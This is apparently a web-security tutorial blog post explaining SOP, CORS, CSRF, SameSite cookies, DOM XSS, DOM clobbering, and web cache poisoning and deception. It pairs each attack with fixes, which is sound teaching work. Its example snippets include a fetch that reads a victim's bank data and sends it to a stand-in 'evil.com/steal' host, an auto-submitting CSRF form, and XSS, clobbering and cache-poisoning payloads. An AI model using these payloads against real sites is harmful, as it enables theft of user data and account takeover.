---
layout: post
title: "Browser Security Deep Dive: SOP, CORS, CSRF, SameSite, the DOM and Web Cache Attacks"
date: 2026-12-09 12:00:00 +0530
tags: [cors, csrf, samesite, dom-xss, cache-poisoning, web-security, appsec, security]
image: /assets/img/card-browser-security.svg
excerpt: "Read vs send: the one distinction that untangles SOP, CORS and CSRF. Plus SameSite and double-submit pitfalls, DOM XSS and DOM clobbering, and how web cache poisoning and web cache deception actually work, with request/response examples."
---

Most confusion in browser security comes from mixing up two questions: **can a
page _send_ a request to another origin?** and **can it _read_ the response?**
Keep those apart and SOP, CORS and CSRF fall into place.

## Same-Origin Policy

An **origin** is `scheme + host + port`.

| URL A | URL B | Same origin? |
|---|---|---|
| `https://bank.com/a` | `https://bank.com/b` | Yes |
| `https://app.bank.com` | `https://api.bank.com` | No: different host |
| `https://bank.com` | `http://bank.com` | No: different scheme |
| `https://bank.com` | `https://bank.com:8443` | No: different port |

SOP stops JavaScript on one origin from **reading** responses from another.
It does **not** stop the browser from **sending** cross-origin requests;
forms, images and scripts have always worked across origins.

## CORS

CORS is how a server **relaxes** SOP for specific origins:

```http
Access-Control-Allow-Origin: https://app.bank.com
Access-Control-Allow-Credentials: true
```

### Preflight

For "non-simple" requests the browser first sends an `OPTIONS` preflight and
only sends the real request if the server approves. A request is non-simple
when:

1. The method isn't GET, HEAD or POST.
2. It carries non-safelisted headers (`Authorization`, `X-Anything`).
3. Its `Content-Type` isn't `application/x-www-form-urlencoded`,
   `multipart/form-data` or `text/plain`. So `application/json` triggers a preflight.

XHR vs `fetch` makes no difference. A blocked CORS read shows up as
`blocked by CORS policy` in the console and a `TypeError: Failed to fetch` in
JavaScript. It isn't a 403: the server often returned 200, and the browser
simply withheld the response from the script.

### CORS misconfigurations

The impact of every CORS misconfiguration is the same: **the attacker's page
reads the logged-in victim's data**.

1. **Reflecting any `Origin`** together with `Allow-Credentials: true`.
2. **Allowing `null`**, which a sandboxed iframe can send.
3. **Loose matching**: `endsWith("bank.com")` accepts `evilbank.com`;
   unanchored regexes accept `bank.com.evil.com`.
4. **Trusting every subdomain or `http://` origins**, so one XSS on
   `blog.bank.com`, or a network attacker, can read the API.

`Access-Control-Allow-Origin: *` can't be combined with credentials; browsers
refuse. That's why reflection is the dangerous pattern.

![CORS misconfiguration: reflected origin with credentials lets evil.com read the victim's bank data](/assets/img/cors-misconfig-flow.svg)

```js
// on https://evil.com
fetch("https://bank.com/api/account", { credentials: "include" })
  .then(r => r.text())
  .then(d => fetch("https://evil.com/steal?d=" + encodeURIComponent(d)));
```

Who does what:

- The **victim's browser** attaches bank.com's cookie, because the script
  asked for `credentials: "include"` and the cookie is `SameSite=None`.
- `Access-Control-Allow-Credentials: true` arrives in **bank's response**. It
  doesn't decide whether the cookie is sent (the request has already left); it
  decides whether the attacker's JavaScript may **read** a credentialed response.
- The **cookie never reaches evil.com**. Only bank's response does.

A safe server-side check uses an exact allowlist:

```python
ALLOWED = {"https://app.bank.com", "https://admin.bank.com"}

origin = request.headers.get("Origin")
if origin in ALLOWED:
    resp.headers["Access-Control-Allow-Origin"] = origin
    resp.headers["Access-Control-Allow-Credentials"] = "true"
    resp.headers["Vary"] = "Origin"          # don't let caches mix origins
```

## CSRF

CSRF makes the victim's browser **send** a state-changing request with their
cookies: transfer money, change the email address. It works because browsers
attach cookies automatically and SOP doesn't block sending.

```html
<!-- on evil.com -->
<form action="https://bank.com/email/change" method="POST">
  <input name="email" value="attacker@evil.com">
</form>
<script>document.forms[0].submit()</script>
```

**Does SOP prevent CSRF? No.** It helps only indirectly: the attacker can't read
an anti-CSRF token, and JSON or custom-header requests trigger a preflight.

**CORS vs CSRF:** CSRF is about sending; CORS misconfiguration is about reading.
They chain: a CORS misconfiguration lets the attacker read a CSRF token, then
use it in a forged request. Say "CORS misconfiguration can bypass CSRF
defenses", not "CORS misconfiguration causes CSRF".

### Defenses

**1. SameSite cookies**, the main browser-level defense:

| Value | Cross-site behaviour |
|---|---|
| `Strict` | Cookie never sent cross-site, not even when following a link |
| `Lax` (Chrome's default) | Sent only on top-level GET navigations (link clicks) |
| `None` (requires `Secure`) | Always sent, the old behaviour |

```http
Set-Cookie: __Host-session=…; Secure; HttpOnly; SameSite=Lax; Path=/
```

The `Lax` gap: if a **state-changing action is reachable via GET**, a plain link
still carries the cookie. In Spring, a bare `@RequestMapping` with no method
accepts every HTTP verb, and Spring Security doesn't apply CSRF checks to GET,
so `GET /account/delete` works with one click. Use `@PostMapping` (or an
explicit method) for anything that changes state.

**2. Anti-CSRF (synchronizer) tokens.** A random token tied to the session,
required on state-changing requests. Per-session tokens are acceptable per
OWASP; the real risk is a token leaking through URLs, logs or `Referer`.

**3. Origin / Referer checks** on state-changing requests. Cheap to add with no
architectural change.

### Double-submit cookie and its weakness

Here the server stores nothing. It sets a random token in a cookie and requires
the same value in a header or body field; equality is the check. The attacker
can't **read** the cookie, so they can't produce a matching value.

The weakness is that the attacker doesn't need to read the cookie if they can
**write** it (cookie tossing):

1. Via XSS on any subdomain (`blog.bank.com`), or a plaintext HTTP response
   under MITM, set `csrf=abc; Domain=.bank.com`.
2. From evil.com, submit a plain form with `csrf=abc` in the body. No custom
   header is needed, so there's no preflight.
3. The server compares cookie `abc` with body `abc`, and the check passes.

**Fix:** use a **signed** double-submit token (an HMAC that includes the session
ID, so the server can tell it issued the token for this session) and the
`__Host-` cookie prefix, which forbids `Domain` and so can't be overwritten from
a subdomain. If there's XSS on `bank.com` itself, no CSRF defense helps; the
attacker's script already runs on the origin.

## The DOM

The **Document Object Model** is the live tree of objects the browser builds
from a page's HTML; JavaScript reads and changes it through `document`. The DOM
can differ from the page source: source is what the server sent, the DOM is
what exists after parsing and scripts run. DOM XSS often shows up only in the
DevTools Elements panel, not in View Source.

### DOM XSS: sources and sinks

DOM XSS happens when attacker-controlled data flows from a **source** into a
dangerous **sink** entirely in the browser.

| Sources | Sinks |
|---|---|
| `location.hash`, `location.search`, `location.href` | `innerHTML`, `outerHTML` |
| `document.referrer` | `document.write` |
| `postMessage` data | `eval`, `setTimeout("string")`, `Function()` |
| `window.name`, storage | `element.src` / `href` with `javascript:` |

For `https://bank.com/page?q=shoes#section2`:
`location.search` is `?q=shoes` and **is sent to the server**;
`location.hash` is `#section2` and **never leaves the browser**, so a payload
there is invisible to server logs and WAFs.

```js
// Vulnerable: hash → innerHTML
document.getElementById("msg").innerHTML =
  decodeURIComponent(location.hash.slice(1));
// Exploit: https://bank.com/page#<img src=x onerror=alert(document.domain)>
```

```js
// Fixed
document.getElementById("msg").textContent =
  decodeURIComponent(location.hash.slice(1));
```

`textContent` inserts text, never markup. Where HTML is genuinely needed,
sanitize with DOMPurify, and back it up with a strict CSP and **Trusted Types**,
which make the browser refuse plain strings in sinks like `innerHTML`.

To find these: search the JavaScript for sources and trace them to sinks, put a
unique canary in the URL and look for it in the DOM, or use Burp's **DOM
Invader**.

### DOM clobbering

Useful when you can inject HTML but not script, e.g. a sanitizer that strips
`<script>` and event handlers but keeps `id` and `name`. Browsers expose
elements with an `id` as globals on `window`:

```js
// page code
let url = window.config || "/static/default.js";
loadScript(url);
```

```html
<!-- attacker-controlled HTML -->
<a id="config" href="https://evil.com/x.js"></a>
```

`window.config` is now the anchor element, and an `<a>` stringifies to its
`href`, so the page loads the attacker's script. Attackers find these patterns
by reading the page's public JavaScript for `window.x || default` style lookups.

**Fix:** declare variables explicitly (`const`/`let`), don't rely on implicit
globals, and have the sanitizer strip `id` and `name` attributes (DOMPurify's
`SANITIZE_DOM` does this).

## Web cache poisoning vs web cache deception

### How caching works

A CDN stores responses as **key → value**. The **cache key** is usually host,
path and query string. Everything else in the request, including most headers,
is **unkeyed**: two requests that differ only in unkeyed parts get the same
cached response.

- First request for a key: **miss**. The CDN fetches from origin and stores the
  response if `Cache-Control` (or a CDN rule such as "cache all `.css`") allows.
- Later requests: **hit**, served from cache until it expires.
- `no-cache` means "store but revalidate"; `no-store` means don't store;
  `private` means only the user's browser may store it.

The CDN doesn't count hits to decide what to cache. One request on a miss is
enough to fill the entry.

![Web cache poisoning pushes a malicious response to all users; web cache deception pulls one victim's private page out](/assets/img/cache-poisoning-vs-deception.svg)

### Web cache poisoning: push in, hits everyone

The attacker finds an **unkeyed input that changes the response**, then makes
sure that response gets cached.

**Attacker's request, sent on a cache miss:**

```http
GET /home HTTP/1.1
Host: bank.com
X-Forwarded-Host: evil.com
```

**Origin code that trusts the header:**

```python
host = request.headers.get("X-Forwarded-Host", "bank.com")
html = f'<script src="https://{host}/static/app.js"></script>'
```

**Response, cached under the key `bank.com/home`:**

```http
HTTP/1.1 200 OK
Cache-Control: public, max-age=3600

<script src="https://evil.com/static/app.js"></script>
```

**Every later visitor** sends a normal `GET /home` with no extra header, gets a
cache hit, and runs the attacker's script.

Why `X-Forwarded-Host`? Load balancers use it to tell the app the original host,
so frameworks trust it to build absolute URLs (scripts, redirects,
password-reset links), and it's rarely part of the cache key. Others to try:
`X-Forwarded-Scheme`/`Proto`, `X-Original-URL`, `X-Rewrite-URL`, query
parameters excluded from the key (`utm_*`), and unkeyed cookies. Burp's
**Param Miner** guesses hidden headers automatically.

In practice:

- **Timing:** the poisoned request must land on a miss, so attackers watch
  `Age`/`max-age` and fire as the entry expires.
- **Geography:** each CDN edge has its own cache, so a wide attack has to poison
  each region.
- **Targets:** high-traffic pages and shared JS files maximise impact.
- **CPDoS** (Cache-Poisoned Denial of Service) is a variant: an unkeyed header
  that makes the origin return an error (e.g. an oversized header), which then
  gets cached and served to everyone.

**Fix:** include every input that affects the response in the cache key, or
strip such headers at the CDN; don't build URLs from forwarded headers; don't
cache error responses.

### Web cache deception: pull out, one victim

The attacker gets a **victim's private response** cached under a URL the
attacker can then fetch.

1. The attacker sends a logged-in victim a link:
   `https://bank.com/account/settings/x.css`
2. The application's routing ignores the trailing `/x.css` and returns the
   victim's settings page, generated with the victim's cookie.
3. The CDN sees `.css`, treats it as a static file, and caches it.
4. The attacker requests the same URL **with no cookie** and receives the
   victim's page from the cache.

No cookie leaks; the cache simply serves whatever is stored under that key. The
root cause is the same as poisoning: the CDN's idea of what the response is
doesn't match what the origin actually returned. Variants use path delimiters
(`;`, `%23`, `%3F`) and normalization differences between CDN and origin.

**Fix:**

- Cache based on the origin's `Cache-Control` and `Content-Type`, not the URL extension.
- Mark authenticated responses `Cache-Control: private, no-store`.
- Return 404 for unexpected path suffixes instead of serving the parent page.

### One line each

- **Poisoning:** an unkeyed input changes the response, and it's cached for
  **everyone** (attacker pushes content in).
- **Deception:** path confusion makes **one victim's** private response
  cacheable (attacker pulls data out).

## Summary

| Topic | Remember |
|---|---|
| SOP | Blocks **reading** cross-origin responses, not sending |
| CORS | Server opt-in to reading; reflected origin + credentials is the bug |
| CSRF | Forged **sending**; SameSite + token + Origin check |
| SameSite=Lax | Still exposed if state changes over GET |
| Double-submit | Breaks if the attacker can **write** the cookie; sign it, use `__Host-` |
| DOM XSS | Source → sink in the browser; `location.hash` never reaches the server |
| DOM clobbering | HTML `id`/`name` shadows globals |
| Cache poisoning | Unkeyed input + cached response = everyone affected |
| Cache deception | Private page cached by extension = one victim exposed |
